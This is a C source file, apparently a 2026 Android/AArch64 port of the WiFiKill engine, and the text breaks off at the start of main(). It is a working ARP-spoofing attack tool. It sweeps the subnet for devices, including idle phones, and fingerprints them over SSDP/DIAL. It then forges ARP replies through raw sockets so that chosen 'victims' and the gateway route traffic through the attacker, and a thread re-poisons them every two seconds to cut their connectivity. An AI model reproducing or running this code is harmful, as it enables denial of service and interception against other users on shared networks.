/*
 * wfk - WiFiKill engine, modern port  (AArch64, PIE, Android 11+)
 * ---------------------------------------------------------------
 * The app originally shipped assets/wfk: a 2011 ARM32 ET_EXEC (non-PIE)
 * binary. Android 10+ refuses to exec non-PIE files, and arm64-only
 * devices cannot execute 32-bit code at all, so that binary is dead.
 *
 * This is a reimplementation that keeps the exact stdin/stdout protocol
 * the existing Java service (net.ponury.wifikill.WFKService) parses, so
 * the app layer needs no protocol changes:
 *
 *   argv   : <local-ip> [--start-ip A] [--stop-ip B] [-v..]
 *   stdin  : "1<ip>"       kill host        (WFKService.setState, true)
 *            "0<ip>"       resurrect host   (WFKService.setState, false)
 *            "<ip>"        kill host        (legacy form)
 *            "stop_search" abort subnet scan
 *            "exit"        quit
 *   stdout : *** PID:<pid>
 *            *** subnet scan initiating
 *            *** subnet scan <percent>
 *            *** subnet scan complete (<n> ips pinged)
 *            *** found=<ip>|<mac>
 *            *** kill confirmed: <ip>
 *            ERROR : <reason>
 *
 * The technique is unchanged: ARP-poison the victim<->gateway pair so the
 * victim's traffic is routed through this device, where the iptables chain
 * installed by WFKService drops or redirects it.
 *
 * Requires root: raw AF_PACKET sockets and iptables are intrinsic to ARP
 * spoofing, same as the original.
 *
 * (c) 2026 port. Original tool by Bartosz Ponurkiewicz.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <linux/if_arp.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#define WFK_VERSION     "0.5"
#define MAX_HOSTS       512
#define SPOOF_PERIOD_S  2
#define WALK_PERIOD_S   4

/* ------------------------------------------------------------------ */
/* state                                                              */

static int  g_verbose = 0;
static int  g_logfd   = -1;
static char g_self_dir[512] = "";

static char g_start_ip[INET_ADDRSTRLEN];
static char g_stop_ip[INET_ADDRSTRLEN];

struct dev {
    char     name[IFNAMSIZ];
    char     ip[INET_ADDRSTRLEN];
    char     mask[INET_ADDRSTRLEN];
    uint8_t  mac[6];
    int      ifindex;
    uint32_t ip_u, mask_u, net_u;
};
static struct dev g_dev;

static char    g_gw_ip[INET_ADDRSTRLEN];
static uint8_t g_gw_mac[6];
static int     g_gw_ok = 0;

struct victim {
    char    ip[INET_ADDRSTRLEN];
    uint8_t mac[6];
    int     confirmed;
};
static struct victim   g_victims[MAX_HOSTS];
static int             g_nvictims = 0;

static char g_seen[MAX_HOSTS][INET_ADDRSTRLEN];
static int  g_nseen = 0;
static pthread_mutex_t g_seen_lock = PTHREAD_MUTEX_INITIALIZER;

static pthread_mutex_t g_state_lock = PTHREAD_MUTEX_INITIALIZER;
static pthread_mutex_t g_out_lock   = PTHREAD_MUTEX_INITIALIZER;

static int g_spoof_sock = -1;

static volatile sig_atomic_t g_quit      = 0;
static volatile sig_atomic_t g_stop_scan = 0;

/* ------------------------------------------------------------------ */
/* output                                                             */

static void emit(const char *fmt, ...) {
    va_list ap;
    pthread_mutex_lock(&g_out_lock);
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fputc('\n', stdout);
    fflush(stdout);
    pthread_mutex_unlock(&g_out_lock);
}

static const char *lvl_name(int l) {
    switch (l) {
    case 0:  return "ERROR";
    case 1:  return "WARN";
    case 2:  return "INFO";
    default: return "DEBUG";
    }
}

/* verbose file log, mirroring the original /sdcard/wifikill.debug */
static void wlog(int lvl, const char *fmt, ...) {
    if (lvl >= 3 && !g_verbose) return;

    char msg[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(msg, sizeof msg, fmt, ap);
    va_end(ap);

    if (g_logfd >= 0) {
        char ts[64];
        time_t t = time(NULL);
        struct tm tmv;
        localtime_r(&t, &tmv);
        strftime(ts, sizeof ts, "%F %T", &tmv);

        char line[1200];
        int n = snprintf(line, sizeof line, "[%s] %s %-6s: %s\n",
                         ts, "wfk", lvl_name(lvl), msg);
        if (n > 0) (void)!write(g_logfd, line, (size_t)n);
    }

    /* Only hard errors go to stdout: WFKService treats any "ERROR : "
     * line as a fatal service condition. */
    if (lvl == 0) emit("ERROR : %s", msg);
}

#define LOG_E(...) wlog(0, __VA_ARGS__)
#define LOG_W(...) wlog(1, __VA_ARGS__)
#define LOG_I(...) wlog(2, __VA_ARGS__)
#define LOG_D(...) wlog(3, __VA_ARGS__)

/* ------------------------------------------------------------------ */
/* helpers                                                            */

static int ip_u32(const char *s, uint32_t *out) {
    struct in_addr a;
    if (!s || !*s || inet_pton(AF_INET, s, &a) != 1) return -1;
    *out = ntohl(a.s_addr);
    return 0;
}

static const char *u32_ip(uint32_t ip, char buf[INET_ADDRSTRLEN]) {
    struct in_addr a;
    a.s_addr = htonl(ip);
    return inet_ntop(AF_INET, &a, buf, INET_ADDRSTRLEN);
}

static void mac_str(const uint8_t m[6], char out[18]) {
    snprintf(out, 18, "%.2x:%.2x:%.2x:%.2x:%.2x:%.2x",
             m[0], m[1], m[2], m[3], m[4], m[5]);
}

static int mac_zero(const uint8_t m[6]) {
    for (int i = 0; i < 6; i++) if (m[i]) return 0;
    return 1;
}

static void msleep(long ms) {
    struct timespec ts;
    ts.tv_sec  = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) < 0 && errno == EINTR) {
        if (g_quit) break;
    }
}

/* ------------------------------------------------------------------ */
/* interface / gateway discovery                                      */

static int default_route(char iface[IFNAMSIZ], char gw[INET_ADDRSTRLEN]) {
    FILE *f = fopen("/proc/net/route", "r");
    if (!f) return -1;

    char line[512];
    int ok = -1;
    if (fgets(line, sizeof line, f)) {
        while (fgets(line, sizeof line, f)) {
            char ifn[IFNAMSIZ] = {0};
            unsigned long dest = 0, gate = 0, flags = 0;
            if (sscanf(line, "%15s %lx %lx %lx", ifn, &dest, &gate, &flags) != 4)
                continue;
            /* Destination 0 == default. Some stacks leave RTF_GATEWAY off
             * for a directly reachable default, so accept a usable gateway
             * address either way. */
            if (dest != 0) continue;
            if (gate == 0) continue;
            struct in_addr a;
            a.s_addr = (uint32_t)gate;
            snprintf(iface, IFNAMSIZ, "%s", ifn);
            inet_ntop(AF_INET, &a, gw, INET_ADDRSTRLEN);
            ok = 0;
            break;
        }
    }
    fclose(f);
    return ok;
}

static int find_device(const char *want_ip) {
    struct ifaddrs *ifa = NULL, *p;
    if (getifaddrs(&ifa) != 0) {
        LOG_E("getifaddrs() failed: %s", strerror(errno));
        return -1;
    }

    struct ifaddrs *best = NULL;
    /* 1: interface carrying the IP the service passed us */
    if (want_ip && *want_ip) {
        for (p = ifa; p; p = p->ifa_next) {
            if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
            char ip[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr,
                      ip, sizeof ip);
            if (strcmp(ip, want_ip) == 0) { best = p; break; }
        }
    }
    /* 2: interface that owns the default route */
    if (!best) {
        char dif[IFNAMSIZ] = {0}, dgw[INET_ADDRSTRLEN] = {0};
        if (default_route(dif, dgw) == 0) {
            for (p = ifa; p; p = p->ifa_next) {
                if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
                if (p->ifa_name && strcmp(p->ifa_name, dif) == 0) { best = p; break; }
            }
        }
    }
    /* 3: first usable IPv4 interface */
    for (p = ifa; p && !best; p = p->ifa_next) {
        if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
        if (!(p->ifa_flags & IFF_UP)) continue;
        if (p->ifa_name && strcmp(p->ifa_name, "lo") == 0) continue;
        best = p;
    }
    if (!best) {
        freeifaddrs(ifa);
        LOG_E("get_dev_info() failed - no usable IPv4 interface");
        return -1;
    }

    snprintf(g_dev.name, sizeof g_dev.name, "%s", best->ifa_name);
    inet_ntop(AF_INET, &((struct sockaddr_in *)best->ifa_addr)->sin_addr,
              g_dev.ip, sizeof g_dev.ip);
    if (best->ifa_netmask)
        inet_ntop(AF_INET, &((struct sockaddr_in *)best->ifa_netmask)->sin_addr,
                  g_dev.mask, sizeof g_dev.mask);
    else
        snprintf(g_dev.mask, sizeof g_dev.mask, "255.255.255.0");
    g_dev.ifindex = (int)if_nametoindex(g_dev.name);

    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        LOG_E("socket(AF_INET, SOCK_DGRAM): %s", strerror(errno));
        freeifaddrs(ifa);
        return -1;
    }
    struct ifreq ifr;
    memset(&ifr, 0, sizeof ifr);
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", g_dev.name);
    if (ioctl(s, SIOCGIFHWADDR, &ifr) < 0) {
        LOG_E("ioctl(SIOCGIFHWADDR): %s", strerror(errno));
        close(s);
        freeifaddrs(ifa);
        return -1;
    }
    memcpy(g_dev.mac, ifr.ifr_hwaddr.sa_data, 6);
    close(s);
    freeifaddrs(ifa);

    if (g_dev.ifindex <= 0) {
        LOG_E("if_nametoindex(%s) failed", g_dev.name);
        return -1;
    }

    ip_u32(g_dev.ip,   &g_dev.ip_u);
    ip_u32(g_dev.mask, &g_dev.mask_u);
    g_dev.net_u = g_dev.ip_u & g_dev.mask_u;

    char ms[18];
    mac_str(g_dev.mac, ms);
    LOG_I("found dev: {%s} ip=%s mask=%s hw=%s",
          g_dev.name, g_dev.ip, g_dev.mask, ms);
    return 0;
}

/* ------------------------------------------------------------------ */
/* ARP                                                                */

static int arp_sock(void) {
    int s = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (s < 0) LOG_E("socket(AF_PACKET, SOCK_RAW): %s", strerror(errno));
    return s;
}

static int arp_xmit(int s, int op,
                    const uint8_t eth_dst[6], const uint8_t eth_src[6],
                    const char *spa, const uint8_t sha[6],
                    const char *tpa, const uint8_t tha[6]) {
    if (s < 0) return -1;

    uint8_t pkt[sizeof(struct ethhdr) + sizeof(struct arphdr) + 20];
    struct ethhdr *eth = (struct ethhdr *)pkt;
    struct arphdr *arp = (struct arphdr *)(pkt + sizeof(struct ethhdr));
    uint8_t *b         = pkt + sizeof(struct ethhdr) + sizeof(struct arphdr);

    memcpy(eth->h_dest,   eth_dst, 6);
    memcpy(eth->h_source, eth_src, 6);
    eth->h_proto = htons(ETH_P_ARP);

    arp->ar_hrd = htons(ARPHRD_ETHER);
    arp->ar_pro = htons(ETH_P_IP);
    arp->ar_hln = 6;
    arp->ar_pln = 4;
    arp->ar_op  = htons((uint16_t)op);

    struct in_addr a;
    memcpy(b, sha, 6);
    inet_pton(AF_INET, spa, &a);
    memcpy(b + 6, &a, 4);
    memcpy(b + 10, tha, 6);
    inet_pton(AF_INET, tpa, &a);
    memcpy(b + 16, &a, 4);

    struct sockaddr_ll sa;
    memset(&sa, 0, sizeof sa);
    sa.sll_family   = AF_PACKET;
    sa.sll_protocol = htons(ETH_P_ARP);
    sa.sll_ifindex  = g_dev.ifindex;
    sa.sll_halen    = 6;
    memcpy(sa.sll_addr, eth_dst, 6);

    if (sendto(s, pkt, sizeof pkt, 0, (struct sockaddr *)&sa, sizeof sa) < 0) {
        LOG_D("sendto: %s", strerror(errno));
        return -1;
    }
    return 0;
}

static void arp_request(int s, const char *ip) {
    static const uint8_t bc[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
    static const uint8_t z[6]  = {0};
    arp_xmit(s, ARPOP_REQUEST, bc, g_dev.mac, g_dev.ip, g_dev.mac, ip, z);
}

/*
 * /proc/net/arp columns: IP address | HW type | Flags | HW address | Mask | Device
 * Note the flag column sits *before* the hardware address.
 */
#define ARP_SCAN_FMT "%63s %x %x %63s %63s %63s"

static int arp_lookup(const char *ip, uint8_t mac[6]) {
    FILE *f = fopen("/proc/net/arp", "r");
    if (!f) return -1;

    char line[512];
    int found = 0;
    if (fgets(line, sizeof line, f)) {           /* header */
        while (fgets(line, sizeof line, f)) {
            char a_ip[64] = {0}, a_hw[64] = {0}, a_mask[64] = {0}, a_dev[64] = {0};
            unsigned int hwtype = 0, flags = 0;
            if (sscanf(line, ARP_SCAN_FMT,
                       a_ip, &hwtype, &flags, a_hw, a_mask, a_dev) < 6)
                continue;
            if (strcmp(a_ip, ip) != 0) continue;
            if (!(flags & 0x2)) continue;               /* ATF_COM */
            if (strcmp(a_hw, "00:00:00:00:00:00") == 0) continue;
            unsigned int m[6];
            if (sscanf(a_hw, "%x:%x:%x:%x:%x:%x",
                       &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) == 6) {
                for (int i = 0; i < 6; i++) mac[i] = (uint8_t)m[i];
                found = 1;
            }
            break;
        }
    }
    fclose(f);
    return found ? 0 : -1;
}

static int resolve_mac(const char *ip, uint8_t mac[6]) {
    if (arp_lookup(ip, mac) == 0) return 0;
    int s = arp_sock();
    if (s < 0) return -1;
    int rc = -1;
    for (int i = 0; i < 6 && !g_quit; i++) {
        arp_request(s, ip);
        msleep(120);
        if (arp_lookup(ip, mac) == 0) { rc = 0; break; }
    }
    close(s);
    return rc;
}

/* ------------------------------------------------------------------ */
/* seen-host bookkeeping                                              */

static int seen_before(const char *ip) {
    for (int i = 0; i < g_nseen; i++)
        if (strcmp(g_seen[i], ip) == 0) return 1;
    return 0;
}

/* returns 1 if newly recorded */
static int mark_seen(const char *ip) {
    int fresh = 0;
    pthread_mutex_lock(&g_seen_lock);
    if (!seen_before(ip) && g_nseen < MAX_HOSTS) {
        snprintf(g_seen[g_nseen++], INET_ADDRSTRLEN, "%s", ip);
        fresh = 1;
    }
    pthread_mutex_unlock(&g_seen_lock);
    return fresh;
}

static void emit_found(const char *ip, const char *mac) {
    if (!mark_seen(ip)) return;
    emit("*** found=%s|%s", ip, mac);
}

/* ------------------------------------------------------------------ */
/* device info via DIAL/SSDP                                          */
/*
 * The OUI only names the Wi-Fi chip vendor, which for smart TVs is almost
 * never the retail brand.  Most Android TV / Chromecast / DIAL devices,
 * however, publish an XML description with friendlyName / manufacturer /
 * modelName.  We fetch it after a host is discovered and forward it as
 *
 *   *** info=<ip>|<friendly>|<manufacturer>|<model>
 *
 * Empty fields become "-" so the app can split on "|" without bounds checks.
 */

#define INFO_TAG_MAX 96

static char g_info_done[MAX_HOSTS][INET_ADDRSTRLEN];
static int  g_ninfo = 0;
static pthread_mutex_t g_info_lock = PTHREAD_MUTEX_INITIALIZER;

static int info_done(const char *ip) {
    int r = 0;
    pthread_mutex_lock(&g_info_lock);
    for (int i = 0; i < g_ninfo; i++)
        if (strcmp(g_info_done[i], ip) == 0) { r = 1; break; }
    pthread_mutex_unlock(&g_info_lock);
    return r;
}

static void info_mark(const char *ip) {
    pthread_mutex_lock(&g_info_lock);
    if (g_ninfo < MAX_HOSTS)
        snprintf(g_info_done[g_ninfo++], INET_ADDRSTRLEN, "%s", ip);
    pthread_mutex_unlock(&g_info_lock);
}

static int xml_tag(const char *buf, const char *tag, char *out, size_t outlen) {
    char open[64], close[64];
    snprintf(open, sizeof open, "<%s>", tag);
    snprintf(close, sizeof close, "</%s>", tag);

    const char *p = strstr(buf, open);
    if (!p) return 0;
    p += strlen(open);
    const char *e = strstr(p, close);
    if (!e) return 0;

    size_t n = (size_t)(e - p);
    if (n >= outlen) n = outlen - 1;
    memcpy(out, p, n);
    out[n] = 0;

    char *s = out;
    while (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n') s++;
    if (s != out) memmove(out, s, strlen(s) + 1);
    size_t l = strlen(out);
    while (l && (out[l - 1] == ' ' || out[l - 1] == '\t' ||
                 out[l - 1] == '\r' || out[l - 1] == '\n'))
        out[--l] = 0;
    return 1;
}

static void field_clean(char *s) {
    if (!s[0]) { s[0] = '-'; s[1] = 0; return; }
    for (char *p = s; *p; p++)
        if (*p == '|' || *p == '\n' || *p == '\r' || *p == '\t') *p = ' ';
}

/* tiny HTTP/1.0 GET with short timeouts - never blocks the scan for long */
static int tcp_get(const char *ip, int port, const char *path,
                   char *buf, size_t buflen) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, ip, &sa.sin_addr) != 1) { close(fd); return -1; }

    int fl = fcntl(fd, F_GETFL, 0);
    fcntl(fd, F_SETFL, fl | O_NONBLOCK);
    int rc = connect(fd, (struct sockaddr *)&sa, sizeof sa);
    if (rc < 0 && errno != EINPROGRESS) { close(fd); return -1; }
    if (rc < 0) {
        struct pollfd pfd;
        pfd.fd = fd; pfd.events = POLLOUT; pfd.revents = 0;
        if (poll(&pfd, 1, 450) <= 0) { close(fd); return -1; }
        int err = 0;
        socklen_t el = sizeof err;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &el) < 0 || err) {
            close(fd);
            return -1;
        }
    }
    fcntl(fd, F_SETFL, fl);

    struct timeval tv;
    tv.tv_sec = 0;
    tv.tv_usec = 700000;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);

    char req[256];
    int rl = snprintf(req, sizeof req,
                      "GET %s HTTP/1.1\r\nHost: %s:%d\r\n"
                      "Accept: */*\r\nConnection: close\r\n"
                      "User-Agent: WiFiKill\r\n\r\n",
                      path, ip, port);
    if (rl <= 0 || write(fd, req, (size_t)rl) != rl) { close(fd); return -1; }

    size_t used = 0;
    while (used + 1 < buflen) {
        ssize_t n = read(fd, buf + used, buflen - 1 - used);
        if (n <= 0) break;
        used += (size_t)n;
        if (strstr(buf, "</root>")) break;
    }
    buf[used] = 0;
    close(fd);
    return (int)used;
}

static void query_info(const char *ip) {
    static const int ports[] = { 8008, 9197 };
    static const char *paths[] = { "/ssdp/device-desc.xml", "/description.xml" };
    char buf[8192];

    for (unsigned pi = 0; pi < sizeof ports / sizeof ports[0]; pi++) {
        for (unsigned ti = 0; ti < sizeof paths / sizeof paths[0]; ti++) {
            int n = tcp_get(ip, ports[pi], paths[ti], buf, sizeof buf);
            LOG_D("info: %s:%d%s -> %d", ip, ports[pi], paths[ti], n);
            if (n <= 0) continue;

            char friendly[INFO_TAG_MAX] = "";
            char manuf[INFO_TAG_MAX]    = "";
            char model[INFO_TAG_MAX]    = "";
            int got = 0;
            if (xml_tag(buf, "friendlyName", friendly, sizeof friendly)) got = 1;
            if (xml_tag(buf, "manufacturer", manuf, sizeof manuf)) got = 1;
            if (xml_tag(buf, "modelName", model, sizeof model)) got = 1;
            LOG_D("info: tags f=[%s] m=[%s] mo=[%s] got=%d",
                  friendly, manuf, model, got);
            if (!got) continue;

            field_clean(friendly);
            field_clean(manuf);
            field_clean(model);
            emit("*** info=%s|%s|%s|%s", ip, friendly, manuf, model);
            return;
        }
    }
}

static void *info_thread(void *arg) {
    (void)arg;

    while (!g_quit) {
        int idx = 0;
        for (;;) {
            char ip[INET_ADDRSTRLEN];
            int have = 0;

            pthread_mutex_lock(&g_seen_lock);
            if (idx < g_nseen) {
                snprintf(ip, sizeof ip, "%s", g_seen[idx++]);
                have = 1;
            }
            pthread_mutex_unlock(&g_seen_lock);

            if (!have) break;
            if (g_quit) break;
            if (strcmp(ip, g_gw_ip) == 0) continue;
            if (info_done(ip)) continue;

            info_mark(ip);
            msleep(250);            /* let the app add the row first */
            query_info(ip);
        }
        for (int t = 0; t < 30 && !g_quit; t++) msleep(100);
    }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* victim list                                                        */

static struct victim *find_victim(const char *ip) {
    for (int i = 0; i < g_nvictims; i++)
        if (strcmp(g_victims[i].ip, ip) == 0) return &g_victims[i];
    return NULL;
}

static void poison_pair(int s, const uint8_t vmac[6], const char *vip) {
    /* victim believes: gateway lives at our MAC */
    arp_xmit(s, ARPOP_REPLY, vmac, g_dev.mac, g_gw_ip, g_dev.mac, vip, vmac);
    /* gateway believes: victim lives at our MAC */
    arp_xmit(s, ARPOP_REPLY, g_gw_mac, g_dev.mac, vip, g_dev.mac, g_gw_ip, g_gw_mac);
}

static void restore_pair(int s, const uint8_t vmac[6], const char *vip) {
    /* hand the real mappings back */
    arp_xmit(s, ARPOP_REPLY, vmac, g_gw_mac, g_gw_ip, g_gw_mac, vip, vmac);
    arp_xmit(s, ARPOP_REPLY, g_gw_mac, vmac, vip, vmac, g_gw_ip, g_gw_mac);
}

static void add_victim(const char *ip) {
    uint8_t mac[6];
    if (resolve_mac(ip, mac) != 0) {
        /* Original wording; the Java layer does not treat this as fatal,
         * so it must not go out as an "ERROR : " line. */
        LOG_W("*** device: `%s' not found!", ip);
        emit("*** device: `%s' not found!", ip);
        return;
    }

    char ms[18];
    mac_str(mac, ms);
    LOG_I("*** killing: %s (%s)", ip, ms);

    pthread_mutex_lock(&g_state_lock);
    struct victim *v = find_victim(ip);
    if (!v) {
        if (g_nvictims < MAX_HOSTS) {
            v = &g_victims[g_nvictims++];
            snprintf(v->ip, sizeof v->ip, "%s", ip);
            memcpy(v->mac, mac, 6);
            v->confirmed = 0;
        }
    } else {
        memcpy(v->mac, mac, 6);
    }
    int fresh = (v && !v->confirmed);
    if (v) v->confirmed = g_gw_ok ? 1 : 0;
    pthread_mutex_unlock(&g_state_lock);

    if (!v) {
        LOG_E("victim table full");
        return;
    }
    if (g_gw_ok) {
        poison_pair(g_spoof_sock, mac, ip);
        if (fresh) emit("*** kill confirmed: %s", ip);
    } else {
        LOG_E("no gateway MAC - cannot spoof");
    }
}

static void del_victim(const char *ip) {
    pthread_mutex_lock(&g_state_lock);
    for (int i = 0; i < g_nvictims; i++) {
        if (strcmp(g_victims[i].ip, ip) != 0) continue;
        restore_pair(g_spoof_sock, g_victims[i].mac, ip);
        LOG_I("*** resurrecting: %s", ip);
        memmove(&g_victims[i], &g_victims[i + 1],
                (size_t)(g_nvictims - i - 1) * sizeof(struct victim));
        g_nvictims--;
        break;
    }
    pthread_mutex_unlock(&g_state_lock);
}

/* ------------------------------------------------------------------ */
/* spoofer thread: keep the poison fresh                              */

static void *spoofer_thread(void *arg) {
    (void)arg;
    LOG_I("arp spoofer thread started");

    while (!g_quit) {
        for (int t = 0; t < SPOOF_PERIOD_S * 10 && !g_quit; t++) msleep(100);
        if (g_quit) break;

        pthread_mutex_lock(&g_state_lock);
        for (int i = 0; i < g_nvictims; i++)
            poison_pair(g_spoof_sock, g_victims[i].mac, g_victims[i].ip);
        pthread_mutex_unlock(&g_state_lock);
    }

    /* leave the network as we found it */
    pthread_mutex_lock(&g_state_lock);
    for (int i = 0; i < g_nvictims; i++)
        restore_pair(g_spoof_sock, g_victims[i].mac, g_victims[i].ip);
    pthread_mutex_unlock(&g_state_lock);
    LOG_I("restoring arp table");
    return NULL;
}

/* ------------------------------------------------------------------ */
/* probe thread: subnet scan                                          */

static int in_range(uint32_t ip) {
    if (!g_start_ip[0]) return 1;
    uint32_t lo, hi;
    if (ip_u32(g_start_ip, &lo)) return 1;
    if (ip_u32(g_stop_ip[0] ? g_stop_ip : g_start_ip, &hi)) hi = lo;
    if (hi < lo) { uint32_t t = lo; lo = hi; hi = t; }
    return ip >= lo && ip <= hi;
}

/*
 * Force the *kernel* to resolve every address in the range.  A raw ARP
 * request we send ourselves is not tracked by the kernel, so the replies are
 * treated as unsolicited and do not reliably land in /proc/net/arp.  Sending
 * ordinary UDP datagrams makes the kernel ARP on our behalf and install the
 * neighbour entry, which is what actually reveals idle phones (WhatsApp users
 * that are not generating traffic at the moment of the scan).
 */
static int kick_sweep(uint32_t first, uint32_t last) {
    int us = socket(AF_INET, SOCK_DGRAM, 0);
    if (us < 0) return -1;

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_family = AF_INET;

    char payload[2] = {0, 0};
    int sent = 0;

    for (uint32_t cur = first; cur <= last && !g_quit && !g_stop_scan; cur++) {
        if (!in_range(cur)) continue;
        char cip[INET_ADDRSTRLEN];
        u32_ip(cur, cip);
        if (strcmp(cip, g_dev.ip) == 0) continue;

        dst.sin_addr.s_addr = htonl(cur);
        /* a few ports that almost always draw a reply and, at the very
         * least, force the kernel to ARP for the destination */
        static const unsigned short ports[] = { 9, 53, 5353, 137, 62078 };
        for (unsigned pi = 0; pi < sizeof ports / sizeof ports[0]; pi++) {
            dst.sin_port = htons(ports[pi]);
            sendto(us, payload, sizeof payload, 0,
                   (struct sockaddr *)&dst, sizeof dst);
        }
        sent++;

        /* the kernel keeps only a handful of unresolved ARP slots
         * (unres_qlen=3), so pace the sweep instead of blasting all 253
         * addresses at once */
        msleep(12);
    }
    close(us);
    return sent;
}

/* read /proc/net/arp and report every reachable host in the subnet */
static void harvest_arp(void) {
    FILE *f = fopen("/proc/net/arp", "r");
    if (!f) return;
    char line[512];
    if (fgets(line, sizeof line, f)) {              /* header */
        while (fgets(line, sizeof line, f)) {
            char a_ip[64] = {0}, a_hw[64] = {0}, a_mask[64] = {0}, a_dev[64] = {0};
            unsigned int hwtype = 0, flags = 0;
            if (sscanf(line, ARP_SCAN_FMT,
                       a_ip, &hwtype, &flags, a_hw, a_mask, a_dev) < 6)
                continue;
            uint32_t a;
            if (ip_u32(a_ip, &a)) continue;
            if ((a & g_dev.mask_u) != g_dev.net_u) continue;
            if (strcmp(a_ip, g_dev.ip) == 0) continue;
            if (!(flags & 0x2)) continue;            /* ATF_COM */
            if (strcmp(a_hw, "00:00:00:00:00:00") == 0) continue;
            if (!in_range(a)) continue;
            emit_found(a_ip, a_hw);
        }
    }
    fclose(f);
}

static void *probe_thread(void *arg) {
    (void)arg;

    uint32_t first = g_dev.net_u + 1;
    uint32_t last  = (g_dev.net_u | ~g_dev.mask_u) - 1;
    if (last <= first) {
        LOG_E("subnet too small to scan");
        return NULL;
    }

    uint32_t total = last - first + 1;
    if (total > 4096) {
        uint32_t lo, hi;
        if (!ip_u32(g_start_ip, &lo) && !ip_u32(g_stop_ip, &hi) && hi > lo) {
            if (lo > first) first = lo;
            last  = hi;
            total = last - first + 1;
        } else {
            total = 4096;
            last  = first + total - 1;
        }
    }

    emit("*** subnet scan initiating");

    int pinged = 0;
    uint32_t step = total / 12 ? total / 12 : 1;

    /* Pass 1: our own raw ARP requests. Fast, and it catches the hosts the
     * kernel already knows about. */
    int s = arp_sock();
    if (s >= 0) {
        for (uint32_t cur = first; cur <= last && !g_quit; cur++) {
            if (g_stop_scan) { LOG_I("*** breaking probe scan! - user request"); break; }

            char cip[INET_ADDRSTRLEN];
            u32_ip(cur, cip);

            if (strcmp(cip, g_dev.ip) != 0 && in_range(cur)) {
                arp_request(s, cip);
                pinged++;
                if ((uint32_t)pinged % step == 0) {
                    int pct = (int)((long long)pinged * 100 / (long long)total);
                    emit("*** subnet scan %d", pct > 100 ? 100 : pct);
                }
            }
            msleep(2);
        }
        close(s);
    }
    if (g_quit) return NULL;

    msleep(400);

    /* Pass 2: let the *kernel* do the ARP by sending real UDP traffic to
     * every address. This is what makes idle phones appear: the kernel
     * installs a proper neighbour entry for each reply, so /proc/net/arp
     * actually lists them. Two rounds catch late / power-saving answers. */
    for (int round = 0; round < 2 && !g_quit && !g_stop_scan; round++) {
        kick_sweep(first, last);
        msleep(900);
        harvest_arp();
    }

    emit("*** subnet scan complete (%d ips pinged)", pinged);
    LOG_I("*** subnet scan complete");
    return NULL;
}

/* ------------------------------------------------------------------ */
/* walker thread: keep discovering hosts without a full rescan        */

static void *walker_thread(void *arg) {
    (void)arg;
    LOG_I("arptable_walker thread started");

    while (!g_quit) {
        for (int t = 0; t < WALK_PERIOD_S * 10 && !g_quit; t++) msleep(100);
        if (g_quit) break;

        FILE *f = fopen("/proc/net/arp", "r");
        if (!f) continue;
        char line[512];
        if (fgets(line, sizeof line, f)) {
            while (fgets(line, sizeof line, f)) {
                char a_ip[64] = {0}, a_hw[64] = {0}, a_mask[64] = {0}, a_dev[64] = {0};
                unsigned int hwtype = 0, flags = 0;
                if (sscanf(line, ARP_SCAN_FMT,
                           a_ip, &hwtype, &flags, a_hw, a_mask, a_dev) < 6)
                    continue;
                uint32_t a;
                if (ip_u32(a_ip, &a)) continue;
                if ((a & g_dev.mask_u) != g_dev.net_u) continue;
                if (strcmp(a_ip, g_dev.ip) == 0) continue;
                if (!(flags & 0x2)) continue;
                if (strcmp(a_hw, "00:00:00:00:00:00") == 0) continue;
                emit_found(a_ip, a_hw);
            }
        }
        fclose(f);
    }
    LOG_I("parsing /proc/net/arp done");
    return NULL;
}

/* ------------------------------------------------------------------ */
/* signal handling                                                    */

static void on_signal(int sig) {
    (void)sig;
    g_quit = 1;
    g_stop_scan = 1;
}

/* ------------------------------------------------------------------ */
/* main: same CLI as the original                                     */

static void usage(void) {
    printf("wfk %s - WiFiKill engine (port)\n", WFK_VERSION);
    printf("Help yourself!\n\tapp by Bartosz [ponury] Ponurkiewicz\n\n");
    printf("usage: wfk <local-ip> [options]\n");
    printf("  -v, --verbose        verbose logging\n");
    printf("  -V, --version        print version and exit\n");
    printf("  -h, --help           this text\n");
    printf("  -s, --start-ip <ip>  first address of the scan range\n");
    printf("  -S, --stop-ip <ip>   last address of the scan range\n");
    printf("\ncommands on stdin: <ip> | 1<ip> | 0<ip> | stop_search | exit\n");
}

static void log_setup(void) {
    /* same idea as the original: a debug log next to the binary */
    if (!g_self_dir[0]) return;
    char p[600];
    snprintf(p, sizeof p, "%s/wifikill.debug", g_self_dir);
    g_logfd = open(p, O_WRONLY | O_CREAT | O_APPEND, 0600);
}

int main(int argc, char **argv) {
    char *want_ip = NULL;

